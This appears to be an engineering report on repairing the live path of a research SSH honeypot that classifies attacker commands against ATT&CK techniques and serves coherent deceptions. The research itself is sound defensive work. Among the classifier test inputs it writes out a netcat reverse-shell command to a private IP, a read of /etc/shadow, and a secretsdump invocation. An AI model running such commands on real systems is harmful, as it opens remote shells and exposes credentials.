# Task 4.6 — Live interactive path repair

Generated: 2026-10-11 · Commits: (this change set)

## Why this exists

The Phase 1–4 artifacts were all built and gated, but the **interactive SSH demo** wired up
a subset of the pipeline and one of the wirings was architecturally wrong. An operator
connecting to the honeypot saw `[defender] action=... verdict=ambiguous` on every command
and no visible reaction, which is a fair description of what the code actually did.

This task audits the live path against the project scope and repairs it. It is a
**deployment/plumbing** task: no classifier or reasoning algorithm was changed, but three
defects were found that materially changed both the demo and the Task 4.4 measurement.

## Finding 1 — the response was not a function of the inference

`LiveSessionEngine.process()` computed a verdict and a policy, then answered from a
command-keyed table:

```python
verdict  = classify(...)
policy   = planner.plan(...)
host.apply_action(policy.action.key)   # mutates FUTURE listings only
response = host.run(normalized)        # keyed on the COMMAND
```

The action's only effect was to add an *exposure* that changed later `ls`/`cat`/`ps`
output. The reply the attacker was waiting on never reflected the decision, so the scope's
"Dynamically generates deceptive responses" was not implemented in the live path.

Compounding it, the planner's explore-mode fallback was `stall` whenever expected
information gain fell below `min_gain` — which was almost always, because a flat
25-candidate prior has almost no entropy to reduce. `stall` has no surface, so the
canonical credential command produced:

```
$ cat /etc/shadow
cat: /etc/shadow: Permission denied
[defender] action=stall ...
```

**Fix.** `VirtualHost.render(command, action, family, tactic)` applies the action's surface
*before* answering, so a coherent deception is visible in the current turn. And the
explore-mode fallback now serves the deception **coherent with the observed behaviour**
instead of stalling.

## Finding 2 — the strongest arm was not in the live loop

Task 4.3 measured semantic retrieval as the best single arm (20.9% top-1 open-vocabulary,
23.1% closed) against 12.7% for the rough/fuzzy granular layer alone. That arm existed only
in `eval/replay.py`; the live path ran the weakest configuration.

The reason the granular layer is weak on one command is structural: its 9 condition
attributes describe the *shape* of a command and cannot see its **target**. Measured
directly:

```
cat /etc/shadow -> T1201 Password Policy Discovery 0.894   (granular only, WRONG)
cat /etc/shadow -> T1003.008 /etc/passwd and /etc/shadow 0.677  (semantic, CORRECT)
```

**Fix.** `src/gnsr/honeypot/semantic.py` loads the Task 1.5/1.6 procedure index and fuses
best-per-technique cosine with the granular membership. It is **optional by construction**:
a missing index or an unreachable embedding server degrades to granular-only rather than
failing the command path.

### Two scaling defects found while wiring the fusion

**(a) Rescaling.** A granular membership spans the full [0, 1]; a bge-m3 cosine between a
short command and technique prose does not. Measured over 18 representative commands (450
scores): **min 0.357, p50 0.514, max 0.677**. The first implementation rescaled min-max
over the retrieved set, which pins the top candidate to exactly 1.0 on *every* query
regardless of match quality — so the fused top membership saturated at exactly 0.5 and
live sessions reported `confidence=0.500` on most turns, destroying the signal. Replaced
with a fixed affine map anchored to the measured band (floor 0.35, ceiling 0.70).

**(b) Fusion weight.** An even 50/50 split let the granular layer's **wrong** top win:

| command | granular top | semantic top | 50/50 result | 2:1 result |
|---|---|---|---|---|
| `secretsdump.py -just-dc` | T1070.004 File Deletion (0.691) | T1003.004 LSA Secrets (0.669) | T1070.004 → defence-evasion surface | **T1003.004 → credential store** |

Task 4.3 measured semantic retrieval at 23.1% top-1 (closed vocabulary) against 11.1% for
the granular layer alone, so the fusion now weights the granular signal at 1/3. The even
split in `granular_engine.fuse` was explicitly a placeholder *"until Phase 4 measures
either side"* — Phase 4 has now measured.

**Note on scope:** the fused configuration (granular + semantic in one arm) is **not** one
of the Task 4.3 ablation arms. The ablation scored them separately; the live path combines
them, which is a new configuration and should be described as such in the write-up.

## Finding 3 — a 30x latency penalty on every embedding call

The semantic arm was initially unusable at **~2.1 s per command**. The cost was not the
model. Ollama itself answered in **0.28 s**, but a fresh `requests.post` to
`http://localhost:11434` took **2130 ms** while the same call to `http://127.0.0.1:11434`
took **69 ms** — on Windows `localhost` resolves to `::1` first while Ollama binds IPv4
only, so every call paid a failed connection attempt.

**Fix.** `semantic_search.embed_texts` now uses a pooled `requests.Session` with
`trust_env=False` and defaults to `127.0.0.1`. Mean live latency fell from ~2100 ms to
**87 ms**.

## Finding 4 — session evidence was computed but never used

`SessionState` already intersected the per-observation upper approximations (Task 4.4), but
the planner and the verdict both read the *single-command* result. The accumulated belief
was displayed as a survivor count and otherwise discarded.

**Fix.** Memberships are summed across the session and restricted to the surviving
hypotheses; the planner plans on that belief, and the `certain` label is derived from a
collapsed survivor set (≤ 2), which is what makes the exploit half of Task 3.4 reachable.

## Effect on the Task 4.4 closed-loop measurement

The planner change is not cosmetic — it changes the controller the harness scores. Re-run
with `scripts/42_run_closed_loop.py` (gate passes, all sensitivity settings still ordered):

| controller | dwell before | dwell after | completed before | completed after | coherent before | coherent after |
|---|---|---|---|---|---|---|
| fixed stall | 3.00 | 3.00 | 0.0% | 0.0% | 0.0% | 0.0% |
| static (`expose_system_inventory`) | 3.17 | 3.17 | 2.0% | 2.0% | 3.2% | 3.2% |
| **granular adaptive** | **3.94** | **5.57** | **14.2%** | **41.5%** | **17.0%** | **46.5%** |
| oracle (upper bound) | 5.58 | 5.58 | 42.3% | 42.3% | 47.4% | 47.4% |

- the adaptive controller moves from **+0.78** to **+2.40 turns** over the static baseline
- the two baselines are unchanged, which is the control: only the adaptive policy differs

The `fixed stall` row is the direct evidence for the fix: stalling scores **0.0% coherent**,
so under the harness's own suspicion model it is a tell that raises suspicion every turn.

## Finding 5 — the Task 4.4 "oracle" is circular, and this repair exposed it

The adaptive controller now sits at **5.57 turns against the oracle's 5.58**. That is not a
triumph; it is a defect in the harness that the repair made visible. Read the harness:

```python
true_family = obs.row.get("binary_family")                       # closed_loop.py
coherent = action.elicits_family == true_family
...
class OracleController:                                          # closed_loop.py
    return self._family_to_action.get(row.get("binary_family"), ...), "oracle"
```

The ground truth the oracle is handed (`row["binary_family"]`) is **the same field the
honeypot can observe directly from the command**, and the oracle's mapping from it to an
action is the same mapping the repaired planner now applies. The catalogue has exactly one
action per behavioural family, so "pick the action coherent with the observed family" and
"pick the action coherent with the true family" are the *same computation*.

**Consequence.** Dwell time in Task 4.4 measures whether a policy uses the observable
behavioural family, not whether granular reasoning helps. Any controller that reads the
command's family saturates the metric. The earlier 71%-of-oracle figure was an artefact of
the adaptive arm *not* using a signal it already had.

**What this does not invalidate.** The baselines-versus-adaptive comparison still holds and
still measures something real (fixed policies lose 2.4 turns). What does not hold is the
reading of the oracle as an *upper bound*, and any claim that the gap to it is "classification
error". The granular layer's contribution has to be argued where it actually is — the
candidate set, the explicit boundary, and technique-level inference — which is the framing
Task 4.5 already leans on.

**Fix options (not applied here; this is a design decision, not a bug fix):**

1. Re-label the oracle as "family-optimal policy (observable)" and drop the ceiling claim.
2. Withhold the family from the honeypot and force it to infer behaviour from the
   classifier's output alone, which would make the oracle meaningful again.
3. Key the deception catalogue on *techniques* rather than families, so coherence is a
   genuine inference problem rather than a lookup.

## The SLM arm — measured, opt-in, off by default

The live path previously omitted the SLM entirely because the offline 27B measured **432 s
per ranking call**. The user directed that the small model (`llama3.2:latest`) be used
instead of the 27B.

`OllamaReasoner` was added (Ollama's OpenAI-compatible endpoint). Measured on this machine:
**5.5 s cold, 0.74 s warm** for one ranking call.

It is **not enabled by default**, on the evidence:

| configuration | mean latency | `cat /etc/shadow` | `nc -e /bin/sh 10.0.4.8 4444` |
|---|---|---|---|
| granular + semantic + KG | 87 ms | T1003.008 (correct) | T1059.004 (correct) |
| + llama3.2 ranking | 2993 ms | T1003.008 | T1003.008 (**worse**) |

The SLM costs ~3 s per command and did not improve the ranking, consistent with Task 4.3
(online SLM 10.6% vs granular 11.1% top-1). It remains available via `--slm` for
comparison; the demo runs without it and labels itself accordingly.

## Scope statement for the live path

> Interactive honeypot path: rough/fuzzy granular reasoning + semantic retrieval + ATT&CK
> knowledge graph, with session-level belief accumulation. The SLM ranking arm is available
> (`--slm`) but disabled by default; it is an offline/batched component at this hardware
> budget.

## Limitations carried forward

- `binary_family` maps `chmod`/`chown` to `other`, so no deception surface is coherent for
  them and the planner falls back to `stall`. Fixing it means regenerating the Phase 2
  decision table, which would invalidate the frozen Task 1.4 split and every downstream
  artifact. Left as-is and recorded.
- Deception coherence accepts either the observed family or the inferred tactic's family.
  The second basis is needed because of the coarsening blind spot above; a stricter single
  basis would make reading `/etc/shadow` incoherent with a credential store.
